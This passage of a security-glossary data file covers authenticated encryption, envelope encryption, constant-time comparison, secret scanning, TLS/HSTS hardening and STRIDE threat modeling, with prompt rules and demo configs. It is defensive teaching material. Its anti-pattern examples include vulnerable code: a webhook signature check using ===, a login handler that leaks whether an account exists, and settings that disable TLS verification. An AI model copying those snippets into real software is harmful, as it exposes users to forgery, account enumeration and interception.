              { value: 1, display: "Yes", detail: "App auth/admin routes remain frame-ancestors 'none'.", state: "active" },
              { value: 1, display: "Strong", detail: "Least-privilege framing.", state: "active" }
            ]
          ],
          summaryReadout: { label: "Clickjacking resistance", value: "Enforced across full ancestor chain" }
        }
      ]
    }
  },
  {
    slug: "authenticated-encryption-aead-gcm",
    term: "Authenticated encryption (AEAD: AES-GCM & ChaCha20)",
    aka: ["AEAD", "AES-256-GCM", "XChaCha20-Poly1305", "AES-GCM-SIV", "associated data AAD"],
    domain: "security-appsec",
    short: "Use AEAD ciphers with unique nonces and bound AAD so tampering fails decryption before plaintext is read.",
    definition: "Unauthenticated encryption modes such as AES-CBC or AES-CTR protect confidentiality only, leaving ciphertexts vulnerable to bit-flipping and padding-oracle attacks unless paired with a carefully ordered Encrypt-then-MAC construction. Authenticated Encryption with Associated Data (AEAD) — notably AES-256-GCM, XChaCha20-Poly1305, and AES-GCM-SIV — combines encryption and integrity authentication in one primitive and binds unencrypted context (Additional Authenticated Data, such as tenant_id, table, and column name) into the tag so ciphertexts cannot be swapped across records. Standard AES-GCM fails catastrophically if a 96-bit nonce is ever reused with the same key, so systems generating random nonces at scale should use XChaCha20-Poly1305's 192-bit nonce, AES-GCM-SIV, or frequent key derivation.",
    voiceLineage: {
      primaryVoice: "Filippo Valsorda · Applied Cryptography",
      voiceId: "owasp-security-engineering",
      traditionNote: "Embodies modern misuse-resistant cryptography: replace homegrown CBC+MAC constructions with vetted AEAD primitives and eliminate nonce-reuse footguns."
    },
    typicalValues: [
      "AES-256-GCM: 96-bit unique nonce (limit random nonces to <= 2^32 messages per key before rotating).",
      "XChaCha20-Poly1305: 192-bit random nonce safe for billions of random encryptions under one key.",
      "Always bind immutable record context (tenant_id, record_id, field_name, key_version) into AAD."
    ],
    implementationNotes: [
      "Use high-level vetted libraries (Tink, libsodium, WebCrypto, Go crypto/cipher) rather than assembling raw block-cipher modes.",
      "Verify the authentication tag before releasing or parsing any decrypted byte; treat decryption failure as a hard error without leaking oracle details.",
      "Include record identity and purpose in AAD so an attacker with database write access cannot copy user A's ciphertext into user B's row.",
      "Choose XChaCha20-Poly1305 or AES-GCM-SIV when stateless distributed workers generate random nonces without a central counter."
    ],
    antiPatterns: [
      "Using AES-ECB (leaks identical plaintext blocks) or raw AES-CBC without Encrypt-then-MAC (exposes padding oracles).",
      "Reusing a fixed or zero IV/nonce with AES-GCM, which leaks plaintext XORs and allows forging arbitrary authentication tags.",
      "Omitting AAD when encrypting database columns, permitting ciphertext swap attacks between rows or tenants.",
      "Returning distinct error messages for invalid padding versus invalid MAC or bad JSON."
    ],
    triggerPhrases: [
      "aes-gcm vs aes-cbc encryption",
      "nonce reuse catastrophic failure aes-gcm",
      "xchacha20-poly1305 vs aes-gcm-siv",
      "padding oracle attack on aes-cbc",
      "bind tenant id in aead associated data",
      "prevent ciphertext swapping between rows"
    ],
    companionTerms: ["envelope-encryption-kms-key-rotation", "constant-time-comparison-timing-attacks"],
    relatedTerms: ["tls-certificate-pinning-hsts", "password-hashing-argon2-salting", "crypto-shredding-erasure", "webhook-hmac-replay-protection"],
    promptRule: "Use vetted AEAD (AES-256-GCM, XChaCha20-Poly1305, or AES-GCM-SIV), guarantee unique nonces per key, and bind tenant/record context in AAD.",
    promptAvoid: "AES-ECB, unauthenticated CBC/CTR, static or reused GCM nonces, and omitting AAD on record encryption.",
    demoConfig: {
      archetype: "architecture-tradeoff-dial",
      caption: "Compare encryption primitives on nonce-misuse safety, padding-oracle immunity, hardware AES-NI speed, and software/mobile speed.",
      axes: ["Nonce-Misuse Safety", "Tamper/Oracle Immunity", "Hardware AES-NI Speed", "Pure-Software Speed"],
      options: [
        {
          id: "aes-cbc",
          label: "Raw AES-CBC (unauthenticated)",
          scores: [30, 10, 82, 55],
          bestFor: "Legacy decryption compatibility only while migrating ciphertexts off CBC.",
          avoidWhen: "Encrypting any new data — vulnerable to bit-flipping and padding oracles."
        },
        {
          id: "aes-256-gcm",
          label: "AES-256-GCM",
          scores: [35, 96, 98, 52],
          bestFor: "FIPS-aligned server workloads with hardware AES-NI and strict nonce uniqueness or envelope DEKs.",
          avoidWhen: "High-volume stateless random nonces under one long-lived key."
        },
        {
          id: "xchacha20",
          label: "XChaCha20-Poly1305",
          scores: [90, 96, 80, 96],
          bestFor: "Distributed services and mobile/edge clients generating random nonces without coordination.",
          avoidWhen: "Environments strictly mandated to use FIPS-140 NIST ciphers only."
        },
        {
          id: "aes-gcm-siv",
          label: "AES-256-GCM-SIV",
          scores: [98, 96, 72, 42],
          bestFor: "High-assurance systems requiring misuse resistance even if a VM snapshot or bug repeats a nonce.",
          avoidWhen: "Streaming multi-gigabyte payloads where two-pass encryption overhead is unacceptable."
        }
      ],
      presets: [
        {
          id: "fips-server",
          label: "FIPS server with envelope DEKs",
          recommendedOptionId: "aes-256-gcm",
          rationale: "Hardware AES-NI throughput plus per-object/rotated DEKs keeps nonce collision risk negligible."
        },
        {
          id: "distributed-random",
          label: "Stateless distributed & mobile clients",
          recommendedOptionId: "xchacha20",
          rationale: "192-bit random nonces make accidental collision astronomically unlikely and run fast without AES-NI."
        },
        {
          id: "misuse-resistant",
          label: "Maximum nonce-reuse resilience",
          recommendedOptionId: "aes-gcm-siv",
          rationale: "Even if a snapshot rollback repeats a nonce, AES-GCM-SIV leaks only whether two plaintexts were identical rather than breaking authentication."
        }
      ]
    }
  },
  {
    slug: "envelope-encryption-kms-key-rotation",
    term: "Envelope encryption & KMS key rotation",
    aka: ["envelope encryption", "DEK and KEK", "KMS key rotation", "key wrapping"],
    domain: "security-appsec",
    short: "Encrypt data locally with per-record DEKs wrapped by a KMS KEK so keys rotate cleanly without moving bulk data.",
    definition: "Envelope encryption separates bulk data encryption from master key custody: the application generates a fresh Data Encryption Key (DEK) locally to encrypt a record or file with AEAD, then calls a Cloud KMS or HSM to wrap (encrypt) only the 32-byte DEK under a Key Encryption Key (KEK) that never leaves the KMS. Storing the wrapped DEK, key version, and encryption context alongside the ciphertext avoids sending large payloads over the network and allows annual KEK rotation without immediately re-encrypting terabytes of rows. Per-tenant KEKs or DEKs also enable fast tenant offboarding via crypto-shredding and isolate blast radius if a single key leaks.",
    voiceLineage: {
      primaryVoice: "Filippo Valsorda · Key Management",
      voiceId: "owasp-security-engineering",
      traditionNote: "Follows cloud KMS cryptographic architecture where master keys stay hardware-bound while fast local DEKs carry the encryption workload."
    },
    typicalValues: [
      "256-bit random DEK per record, file, or bounded data-key cache window (e.g., max 5 min / <= 1,000 encryptions).",
      "Automatic annual KEK rotation in KMS, storing key_version / key_arn metadata alongside every wrapped DEK.",
      "Encryption context (KMS AAD) bound to tenant_id and service_name on every Wrap/Unwrap API call."
    ],
    implementationNotes: [
      "Call KMS GenerateDataKey (or encrypt a locally generated CSPRNG DEK via KMS Wrap) and zero the plaintext DEK from memory once encryption finishes.",
      "Store the wrapped DEK, KMS key ID/version, nonce, and ciphertext together in a versioned envelope header so decryption remains self-describing across rotations.",
      "Pass tenant_id in EncryptionContext. Restrict kms:Decrypt by policy so kms:EncryptionContext:tenant_id must match the caller's authorized tenant.",
      "Cache unwrapped DEKs only with strict TTL and usage-count limits when KMS QPS or latency makes per-row KMS calls prohibitive."
    ],
    antiPatterns: [
      "Hardcoding a single static AES key in an environment variable across all tenants and never rotating it.",
      "Sending entire multi-megabyte files directly to KMS Encrypt APIs, hitting payload caps and throttling quotas.",
      "Rotating a KEK without persisting key version metadata, or only re-wrapping DEKs after a compromise that may have exposed them, instead of re-encrypting the data under new DEKs.",
      "Sharing one plaintext DEK across all rows forever, letting AES-GCM nonce reuse or a single leak expose the entire database."
    ],
    triggerPhrases: [
      "how does envelope encryption dek kek work",
      "rotate kms encryption keys without downtime",
      "avoid hitting kms rate limits when encrypting rows",
      "encrypt customer database fields with kms",
      "per tenant encryption keys in saas",
      "rewrap data encryption keys after key rotation"
    ],
    companionTerms: ["authenticated-encryption-aead-gcm", "secret-scanning-pre-commit-vaulting"],
    relatedTerms: ["crypto-shredding-erasure", "service-account-oidc-workload-identity", "secret-rotation-short-lived-credentials", "multi-tenant-row-level-security"],
    promptRule: "Encrypt payloads locally with AEAD using fresh DEKs wrapped by a hardware-backed KMS KEK with tenant-scoped permissions and EncryptionContext, and store versioned envelope metadata for rotation.",
    promptAvoid: "single static env-var encryption keys, sending bulk payloads to KMS, or omitting EncryptionContext and key version metadata.",
    demoConfig: {
      archetype: "tree-hierarchy-split",
      caption: "A single static app key versus wrapped per-tenant DEKs. KMS policy limits each tenant role to its own encryption context.",
      modes: [
        {
          id: "envelope-kms",
          label: "Envelope Encryption (KMS KEK -> DEKs)",
          rollup: "none",
          root: {
            label: "Cloud KMS KEK v2 (HSM-resident, never exported)",
            value: "Rotates annually",
            children: [
              {
                label: "Tenant A wrapped DEK (context: tenant=A)",
                value: "32B AES-256-GCM",
                badge: "isolated",
                children: [
                  { label: "Row #1042 ciphertext + nonce + AAD", value: "local AEAD" },
                  { label: "Row #1043 ciphertext + nonce + AAD", value: "local AEAD" }
                ]
              },
              {
                label: "Tenant B wrapped DEK (context: tenant=B)",
                value: "32B AES-256-GCM",
                badge: "isolated",
                children: [
                  { label: "Row #2088 ciphertext + nonce + AAD", value: "local AEAD" }
                ]
              }
            ]
          },
          reconciliationNote: "Automatic AWS KMS rotation leaves existing wrapped DEKs usable; destroying every copy of Tenant B's DEK, including wrapped copies in backups, crypto-shreds Tenant B without affecting Tenant A."
        },
        {
          id: "single-static-key",
          label: "Single Static Env-Var Key (anti-pattern)",
          rollup: "none",
          root: {
            label: "APP_AES_KEY in .env (plaintext in every pod)",
            value: "Never rotates",
            children: [
              {
                label: "All Tenant A + Tenant B rows share 1 key",
                value: "100% blast radius",
                badge: "high risk",
                children: [
                  { label: "Rotation requires full-table rewrite", value: "downtime risk" },
                  { label: "Single memory/env leak exposes all tenants", value: "uncontained" }
                ]
              }
            ]
          },
          reconciliationNote: "A single shared static key couples every tenant's blast radius and turns routine key rotation into a risky full-table migration."
        }
      ]
    }
  },
  {
    slug: "constant-time-comparison-timing-attacks",
    term: "Constant-time comparison & timing side channels",
    aka: ["timing attack", "timingSafeEqual", "constant-time equality", "HMAC timing oracle"],
    domain: "security-appsec",
    short: "Compare MACs, API keys, and reset tokens in constant time so response latency never leaks secret bytes.",
    definition: "Ordinary string and byte-array equality operators (`===`, `==`, `memcmp`) short-circuit on the first mismatching byte, making requests with more matching leading bytes take measurably longer. Over a local network or with enough statistical samples, an attacker can recover an HMAC signature, webhook secret, or API token one byte at a time via this timing side channel. Defense compares secrets using standard-library constant-time routines (`crypto.timingSafeEqual`, `hmac.compare_digest`, `subtle.ConstantTimeCompare`), normalizing variable-length inputs first by hashing both values with an ephemeral-keyed HMAC so length mismatches do not leak either.",
    voiceLineage: {
      primaryVoice: "Bruce Schneier · Cryptographic Engineering",
      voiceId: "owasp-security-engineering",
      traditionNote: "Draws from cryptographic engineering practice treating implementation side channels — timing, length leaks, and error oracles — as first-class breaks."
    },
    typicalValues: [
      "Always use runtime primitives: Node `crypto.timingSafeEqual`, Python `hmac.compare_digest`, Go `crypto/subtle.ConstantTimeCompare`.",
      "Hash both candidate and expected secrets with SHA-256 (or keyed HMAC) before constant-time comparison when lengths can differ.",
      "Run a dummy Argon2id / bcrypt verification when a login email does not exist so timing does not enumerate valid accounts."
    ],
    implementationNotes: [
      "Never roll your own XOR loop in JIT-compiled JS/Java or optimizing C compilers that may reintroduce branches; call the audited standard-library constant-time helper.",
      "Because Node's `crypto.timingSafeEqual(a, b)` throws a RangeError if Buffer lengths differ, compute `HMAC(ephemeralKey, a)` and `HMAC(ephemeralKey, b)` and compare the equal-length 32-byte digests.",
      "Apply constant-time checks to webhook HMAC signatures, CSRF tokens, password-reset tokens, and static internal API tokens.",
      "Eliminate account-enumeration timing gaps on login by verifying against a precomputed dummy hash when a user lookup misses."
    ],
    antiPatterns: [
      "Verifying webhook HMACs with `if (req.headers['x-signature'] !== expectedHex)`.",
      "Short-circuiting with `if (a.length !== b.length) return false;` before `timingSafeEqual` on variable-length secrets, which still leaks exact secret length.",
      "Returning an instant 401 for unknown emails while taking 200 ms to hash Argon2id for existing emails.",
      "Returning different HTTP error messages or response times for bad signature versus bad timestamp."
    ],
    triggerPhrases: [
      "timing attack on hmac webhook verification",
      "crypto timingSafeEqual buffer length error",
      "compare api keys in constant time",
      "login response time enumerates valid emails",
      "why is === unsafe for comparing signatures",
      "hmac compare_digest python side channel"
    ],
    companionTerms: ["authenticated-encryption-aead-gcm", "password-hashing-argon2-salting"],
    relatedTerms: ["webhook-hmac-replay-protection", "session-fixation-cookie-flags", "tls-certificate-pinning-hsts", "jwt-validation-revocation-pitfalls"],
    promptRule: "Verify HMACs, API keys, and tokens with standard-library constant-time comparison after fixed-length digest normalization, and equalize login timing on missing users.",
    promptAvoid: "string === comparisons on secrets, unguarded length early-returns, or skipping dummy hash work on unknown accounts.",
    demoConfig: {
      archetype: "eval-rubric-grader",
      caption: "Code-review checks across three secret-verification handlers: naive check (judge) versus constant-time side-channel audit (human oracle).",
      cases: [
        {
          id: "webhook-eq",
          prompt: "if (req.headers['x-hub-sig'] === computeHmac(body)) { accept(); }",
          outputExcerpt: "Naive review approves HMAC presence, but === short-circuits on the first differing hex character.",
          rubricChecks: [
            { criterion: "Uses constant-time digest comparison", humanPass: false, judgePass: true, failureMode: "early-exit string === leaks prefix match timing" },
            { criterion: "Avoids throwing or leaking length differences", humanPass: false, judgePass: true, failureMode: "plain string comparison leaks length immediately" }
          ]
        },
        {
          id: "login-enum",
          prompt: "const user = await db.findUser(email); if (!user) return 401; return verifyArgon2(pw, user.hash);",
          outputExcerpt: "Returns 401 in 2 ms for unknown emails vs. 180 ms for real users, exposing an account enumeration oracle.",
          rubricChecks: [
            { criterion: "Equalizes response latency for unknown vs known emails", humanPass: false, judgePass: true, failureMode: "missing dummy Argon2 verification leaks user existence" }
          ]
        },
        {
          id: "hmac-normalized",
          prompt: "timingSafeEqual(hmac(k, provided), hmac(k, expected))",
          outputExcerpt: "Fixed 32-byte HMAC outputs compared with crypto.timingSafeEqual; zero length or byte-prefix timing leak.",
          rubricChecks: [
            { criterion: "Normalizes arbitrary input lengths before comparison", humanPass: true, judgePass: true },
            { criterion: "Uses audited standard-library constant-time primitive", humanPass: true, judgePass: true }
          ]
        }
      ],
      strictModeToggleLabel: "Strict constant-time side-channel gate"
    }
  },
  {
    slug: "secret-scanning-pre-commit-vaulting",
    term: "Secret scanning",
    aka: ["git push protection", "secrets manager vaulting", "credential leak prevention"],
    domain: "security-appsec",
    short: "Block hardcoded secrets before push, store runtime secrets in a vault, and treat any pushed secret as burned.",
    definition: "Hardcoded API keys, database URLs, and private keys committed to Git remain permanently reachable in commit history, forks, CI caches, and developer clones even after a follow-up commit deletes the line. Effective secret hygiene combines preventive gates — pre-commit scanners (gitleaks, trufflehog) and Git host push protection that reject pushes containing known token patterns — with runtime secret injection from a managed vault (AWS Secrets Manager, GCP Secret Manager, Vault) or workload identity. Any secret that ever crosses a push boundary or public log must be treated as immediately compromised, rotated, and revoked rather than merely force-pushed away.",
    voiceLineage: {
      primaryVoice: "Troy Hunt · Secrets & Credential Hygiene",
      voiceId: "owasp-security-engineering",
      traditionNote: "Reflects real-world breach response experience showing that bots harvest leaked Git credentials within seconds, making prevention and automated revocation mandatory."
    },
    typicalValues: [
      "Multi-layer scanning: local pre-commit hook + repo push protection + CI full-history diff scan.",
      "Automated partner revocation / rotation SLA measured in minutes once a token pattern is detected.",
      "Zero `.env` files with production secrets on developer laptops; inject secrets at runtime via IAM/vault."
    ],
    implementationNotes: [
      "Enable GitHub/GitLab Push Protection and secret scanning across every public and private repo, plus a pre-commit scanner like gitleaks.",
      "Use structured vendor token prefixes (e.g., `ghp_`, `sk_live_`, custom app prefix + checksum) so automated scanners achieve near-zero false positives.",
      "Load runtime secrets from a secrets manager or KMS-encrypted config at container start or via short-lived sidecar mounts, never baked into container images or build args.",
      "When a leak occurs, rotate and revoke the credential first, audit its access logs for abuse, and only then scrub Git history."
    ],
    antiPatterns: [
      "Committing `.env` or API keys, deleting them in the next commit, and assuming the secret is safe without rotating it.",
      "Passing secrets via Docker `ARG` or `ENV` build instructions, which permanently bake them into image layers and `docker history`.",
      "Sharing a single production database password or Stripe key across laptops in Slack or Notion.",
      "Turning off secret scanning because of one false positive in a test fixture instead of using a clearly fake marker."
    ],
    triggerPhrases: [
      "accidentally committed api key to git",
      "prevent secrets from being pushed to github",
      "docker build arg leaks secrets in image layers",
      "gitleaks trufflehog pre commit secret scanning",
      "move hardcoded credentials into secrets manager",
      "should i rotate a leaked key after git filter-repo"
    ],
    companionTerms: ["service-account-oidc-workload-identity", "envelope-encryption-kms-key-rotation"],
    relatedTerms: ["secret-rotation-short-lived-credentials", "sbom-dependency-pinning-lockfiles", "typosquatting-dependency-confusion"],
    promptRule: "Block secrets with pre-commit hooks and push protection, inject runtime secrets from a vault or workload identity, never bake secrets into images, and immediately revoke any leaked key.",
    promptAvoid: "deleting leaked keys without rotating them, Docker ARG/ENV secrets, or storing production credentials in local .env files.",
    demoConfig: {
      archetype: "dag-pipeline-flow",
      caption: "Developer accidentally leaves a live API key in a commit. Compare an unprotected repo against pre-commit + push protection + vaulting.",
      nodes: [
        { id: "dev", label: "git commit with API key", layer: "Workstation" },
        { id: "precommit", label: "Pre-commit gitleaks hook", layer: "Local Gate" },
        { id: "push", label: "Git host push protection", layer: "Remote Gate" },
        { id: "vault", label: "Runtime Secrets Manager", layer: "Cloud Vault" },
        { id: "revoke", label: "Auto-alert & key revocation", layer: "Response" }
      ],
      edges: [
        { from: "dev", to: "precommit" },
        { from: "precommit", to: "push" },
        { from: "push", to: "vault" },
        { from: "vault", to: "revoke" }
      ],
      scenarios: [
        {
          id: "unprotected-leak",
          label: "No scanning; deleted in follow-up commit only",
          nodeStates: { dev: "degraded", precommit: "skipped", push: "skipped", vault: "skipped", revoke: "failed" },
          summaryMetric: { label: "Time to credential abuse", value: "< 60 s (bots scrape commit)" },
          explanation: "The secret lands in Git history and automated scanners exploit it within seconds; deleting the line in a second commit leaves the key live in commit history."
        },
        {
          id: "gated-vault",
          label: "Pre-commit + Push Protection + Vault runtime injection",
          nodeStates: { dev: "healthy", precommit: "healthy", push: "healthy", vault: "healthy", revoke: "skipped" },
          summaryMetric: { label: "Secrets reaching Git", value: "0 (blocked before push)" },
          explanation: "The local hook catches the token before commit, remote push protection acts as a server-side backstop, and production fetches secrets directly from the vault."
        },
        {
          id: "bypass-revoked",
          label: "Hook bypassed; push protection triggers instant revoke",
          nodeStates: { dev: "degraded", precommit: "skipped", push: "healthy", vault: "healthy", revoke: "replaying" },
          summaryMetric: { label: "Containment", value: "Push rejected; leaked key rotated" },
          explanation: "Even if a developer passes --no-verify locally, remote push protection blocks the commit and forces immediate rotation of the exposed key."
        }
      ]
    }
  },
  {
    slug: "tls-certificate-pinning-hsts",
    term: "HTTPS hardening",
    aka: ["HSTS preload", "TLS 1.3 hardening", "certificate transparency", "HTTP downgrade defense"],
    domain: "security-appsec",
    short: "Require TLS 1.2+ (prefer 1.3), HSTS preload, and CT monitoring instead of brittle static leaf-certificate pinning.",
    definition: "Transport Layer Security protects confidentiality and integrity on the wire, but an attacker on a hostile network can still intercept an initial plaintext HTTP request via SSL-stripping unless the browser already knows the domain is HTTPS-only. Browsers upgrade HTTP to HTTPS before sending a request when they have a cached HTTP Strict Transport Security (HSTS) policy or a matching preload list entry. Modern transport hygiene pairs TLS 1.3 (dropping legacy TLS 1.0/1.1 and weak ciphers) with Certificate Transparency (CT) log monitoring and CAA DNS records, avoiding static leaf-certificate pinning that causes outages during routine ACME/Let's Encrypt rotations.",
    voiceLineage: {
      primaryVoice: "Filippo Valsorda · Transport Security",
      voiceId: "owasp-security-engineering",
      traditionNote: "Follows modern TLS operations practice favoring automated short-lived ACME certificates, HSTS preload, and CT monitoring over fragile manual cert pinning."
    },
    typicalValues: [
      "Strict-Transport-Security: max-age=63072000; includeSubDomains; preload (2 years, rolled out incrementally from 300 s first).",
      "Minimum protocol TLS 1.2 (AEAD/ECDHE ciphers only) with TLS 1.3 preferred; disable TLS 1.0, TLS 1.1, and RC4/3DES/CBC suites.",
      "Automated 90-day (or shorter) ACME certificate renewal + DNS CAA records restricting which CAs may issue certs for the domain."
    ],
    implementationNotes: [
      "Roll out HSTS in stages (`max-age=300; includeSubDomains`, then `86400`, then `63072000` with `preload` added) after verifying every subdomain supports valid HTTPS. Then submit the domain at hstspreload.org and check that browsers have received the entry.",
      "Publish DNS CAA records specifying your authorized Certificate Authorities and monitor Certificate Transparency logs for unexpected cert issuance.",
      "Never disable TLS certificate verification (`rejectUnauthorized: false` or `verify=False`) in backend HTTP clients, SDKs, or staging scripts.",
      "Avoid hardcoded leaf-cert pinning in mobile apps unless you maintain redundant backup pins and an emergency update channel; prefer OS trust stores + CT."
    ],
    antiPatterns: [
      "Hardcoding a leaf TLS certificate hash in a mobile app so routine certificate rotation bricks older app versions.",
      "Setting `NODE_TLS_REJECT_UNAUTHORIZED=0` or `requests.get(url, verify=False)` to silence a certificate error, silently enabling MitM interception.",
      "Redirecting HTTP to HTTPS without HSTS, leaving every plain HTTP request open to SSL-stripping on public Wi-Fi.",
      "Enabling `includeSubDomains; preload` before checking whether legacy internal or partner subdomains support HTTPS."
    ],
    triggerPhrases: [
      "hsts preload rollout best practices",
      "tls certificate pinning outage during rotation",
      "ssl stripping attack on first http request",
      "node_tls_reject_unauthorized 0 security risk",
      "dns caa records and certificate transparency",
      "disable tls 1.0 and 1.1 weak ciphers"
    ],
    companionTerms: ["security-headers-defense-in-depth", "authenticated-encryption-aead-gcm"],
    relatedTerms: ["mtls-service-mesh-identity", "session-fixation-cookie-flags", "constant-time-comparison-timing-attacks", "passkeys-webauthn-phishing-resistance"],
    promptRule: "Enforce TLS 1.3/modern TLS 1.2, stage HSTS with includeSubDomains and preload, submit the domain for preloading, restrict CAs via DNS CAA + CT monitoring, and ban disabling TLS verification.",
    promptAvoid: "brittle leaf-certificate pinning, NODE_TLS_REJECT_UNAUTHORIZED=0 / verify=False, and unencrypted HTTP redirects without HSTS.",
    demoConfig: {
      archetype: "schema-contract-validator",
      caption: "Transport security policy contract evaluated across TLS version, HSTS header, CA issuance controls, and client verification.",
      baselineSchema: [
        { field: "minTlsVersion", type: "enum", required: true, constraint: "TLS 1.2 (AEAD/ECDHE) with TLS 1.3 preferred" },
        { field: "hstsHeader", type: "string", required: true, constraint: "max-age=63072000; includeSubDomains; preload" },
        { field: "issuanceControl", type: "policy", required: true, constraint: "DNS CAA + CT log alerts (no brittle leaf pin)" },
        { field: "clientVerify", type: "boolean", required: true, constraint: "true (hostname + chain verified)" }
      ],
      mutations: [
        {
          id: "modern-tls-hsts",
          label: "TLS 1.3 + staged HSTS preload + CAA + CT monitoring",
          diffSummary: "Matches full modern transport security contract",
          severity: "compatible",
          failingChecks: [],
          downstreamImpact: "Browsers with a cached or preloaded policy block HTTP downgrades. CT monitoring flags unexpected certificate issuance."
        },
        {
          id: "verify-disabled",
          label: "Set verify=False / rejectUnauthorized: false in API client",
          diffSummary: "~ clientVerify: false",
          severity: "breaking",
          failingChecks: ["disables certificate chain & hostname validation", "any active MitM proxy intercepts tokens and payloads"],
          downstreamImpact: "Strips away authentication from TLS, turning HTTPS into unverified encryption against an active attacker."
        },
        {
          id: "leaf-pinning",
          label: "Hardcode leaf certificate SHA-256 pin in mobile app",
          diffSummary: "~ issuanceControl: static leaf pin",
          severity: "warning",
          failingChecks: ["automated 90-day cert renewal breaks un-updated clients"],
          downstreamImpact: "Causes self-inflicted production outages during emergency key revocation or normal ACME renewals."
        },
        {
          id: "no-hsts-tls10",
          label: "Allow TLS 1.0 and omit Strict-Transport-Security",
          diffSummary: "~ minTlsVersion: TLS 1.0, hstsHeader: omitted",
          severity: "breaking",
          failingChecks: ["first HTTP request vulnerable to SSL stripping", "legacy TLS 1.0 exposes deprecated ciphers"],
          downstreamImpact: "Users on untrusted Wi-Fi can be downgraded to plaintext HTTP before the HTTPS redirect reaches the browser."
        }
      ]
    }
  },
  {
    slug: "stride-threat-modeling",
    term: "STRIDE threat modeling & trust boundaries",
    aka: ["STRIDE", "threat modeling", "data flow diagram DFD", "trust boundary analysis"],
    domain: "security-appsec",
    short: "Map components and trust boundaries before coding, then systematically check Spoofing through Privilege Escalation.",
    definition: "Threat modeling is the design-time practice of asking four concrete questions — what are we building, what can go wrong, what are we going to do about it, and did we do a good job — before code ships. Drawing a Data Flow Diagram (DFD) highlights every trust boundary where data crosses from a lower-privilege zone (browser, third-party webhook, untrusted LLM content) to a higher-privilege zone (API, database, KMS). Walking each boundary with the STRIDE mnemonic (Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege) turns vague security anxiety into concrete, ticketable engineering mitigations.",
    voiceLineage: {
      primaryVoice: "Adam Shostack · Threat Modeling",
      voiceId: "owasp-security-engineering",
      traditionNote: "Directly reflects Adam Shostack's Four Question Framework and STRIDE methodology for embedding lightweight, continuous threat modeling into engineering design reviews."
    },
    typicalValues: [
      "Lightweight 30–60 minute threat model during RFC / design review for any new trust boundary, auth flow, or external integration.",
      "4–8 concrete DFD elements + explicit trust boundaries; every high-severity finding maps to a tracked mitigation or documented risk acceptance.",
      "Revisit the threat model whenever a new data source, tenant boundary, or AI tool capability is added."
    ],
    implementationNotes: [
      "Start with a 10-minute whiteboard or Mermaid DFD showing processes, data stores, external actors, data flows, and red dashed trust boundaries.",
      "Apply STRIDE per trust-boundary crossing rather than brainstorming random CVEs: Spoofing -> AuthN, Tampering -> Integrity/AEAD, Repudiation -> Audit logs, Info Disclosure -> AuthZ/Encryption, DoS -> Rate limits/Quotas, EoP -> Least privilege.",
      "Record each finding with its boundary, attack precondition, concrete mitigation, and verification test so security reviews produce code changes, not shelfware PDFs.",
      "Include AI-specific trust boundaries (untrusted retrieved documents, MCP tool responses, model outputs flowing to sinks) alongside classic web boundaries."
    ],
    antiPatterns: [
      "Running threat modeling only once a year for compliance audits after the architecture is already deployed in production.",
      "Listing generic vulnerabilities without drawing trust boundaries or naming which flow crosses them.",
      "Treating a threat model as a 40-page static Word doc that nobody updates when features change.",
      "Leaving identified threats as 'monitor later' with no owner, mitigation PR, or explicit risk sign-off."
    ],
    triggerPhrases: [
      "how to run a stride threat model",
      "security design review before building feature",
      "map trust boundaries in data flow diagram",
      "what can go wrong four question framework",
      "threat model new api or ai agent architecture",
      "spoofing tampering repudiation elevation of privilege"
    ],
    companionTerms: ["security-headers-defense-in-depth", "egress-firewall-metadata-imds-v2"],
    relatedTerms: ["idor-bola-object-level-authz", "prompt-injection-boundaries", "model-extraction-rate-guardrails", "pre-mortem-risk-register", "zero-trust-least-privilege"],
    promptRule: "Sketch a DFD with explicit trust boundaries during design review, walk each crossing with STRIDE, and turn findings into concrete mitigations and negative tests.",
    promptAvoid: "post-launch-only threat models, boundary-free checklists, or unowned findings without tracked mitigations.",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "STRIDE threat matrix across three trust-boundary crossings in a SaaS billing + AI support API, comparing an unmodeled design against a mitigated architecture.",
      rowLabels: ["Spoofing", "Tampering", "Repudiation", "Info Disclosure", "Denial of Service", "Elevation of Priv."],
      colLabels: ["Client -> API", "Webhook -> Worker", "Doc -> Agent Tool"],
      colorScale: "status",
      modes: [
        {
          id: "unmodeled",
          label: "Unmodeled initial RFC",
          cells: [
            [
              { value: 0, display: "Open", detail: "Weak JWT alg check allows forged tokens.", state: "warn" },
              { value: 0, display: "Open", detail: "Unsigned webhook accepted from any IP.", state: "warn" },
              { value: 0, display: "Open", detail: "Agent trusts caller-supplied user_id text.", state: "warn" }
            ],
            [
              { value: 0, display: "Open", detail: "Client-supplied price_cents trusted in checkout.", state: "warn" },
              { value: 0, display: "Open", detail: "No HMAC signature over raw body.", state: "warn" },
              { value: 0, display: "Open", detail: "Indirect prompt injection alters tool args.", state: "warn" }
            ],
            [
              { value: 0, display: "Open", detail: "No immutable audit trail of admin actions.", state: "warn" },
              { value: 0, display: "Open", detail: "Webhook delivery IDs not logged.", state: "warn" },
              { value: 0, display: "Open", detail: "Tool executions lack principal attribution.", state: "warn" }
            ],
            [
              { value: 0, display: "Open", detail: "BOLA on /invoices/{id} exposes other tenants.", state: "warn" },
              { value: 1, display: "Low", detail: "Worker returns 200 empty body only.", state: "active" },
              { value: 0, display: "Open", detail: "RAG omits document ACL filter.", state: "warn" }
            ],
            [
              { value: 0, display: "Open", detail: "No per-tenant rate limit or body cap.", state: "warn" },
              { value: 0, display: "Open", detail: "Unbounded sync processing on bursts.", state: "warn" },
              { value: 0, display: "Open", detail: "No step budget or token cap on loop.", state: "warn" }
            ],
            [
              { value: 0, display: "Open", detail: "Mass assignment lets user set role=admin.", state: "warn" },
              { value: 0, display: "Open", detail: "Worker runs as root with wildcard IAM.", state: "warn" },
              { value: 0, display: "Open", detail: "Agent holds write/delete tools on untrusted text.", state: "warn" }
            ]
          ],
          summaryReadout: { label: "Unmitigated STRIDE cells", value: "17 of 18 exposed" }
        },
        {
          id: "mitigated",
          label: "Mitigated threat model",
          cells: [
            [
              { value: 1, display: "Mitigated", detail: "Pinned RS256/WebAuthn + short-lived sessions.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Constant-time HMAC + 5-min replay window.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Server-bound principal passed out-of-band.", state: "active" }
            ],
            [
              { value: 1, display: "Mitigated", detail: "Server-side price lookup + strict Zod schema.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Verified raw-body HMAC signature.", state: "active" },
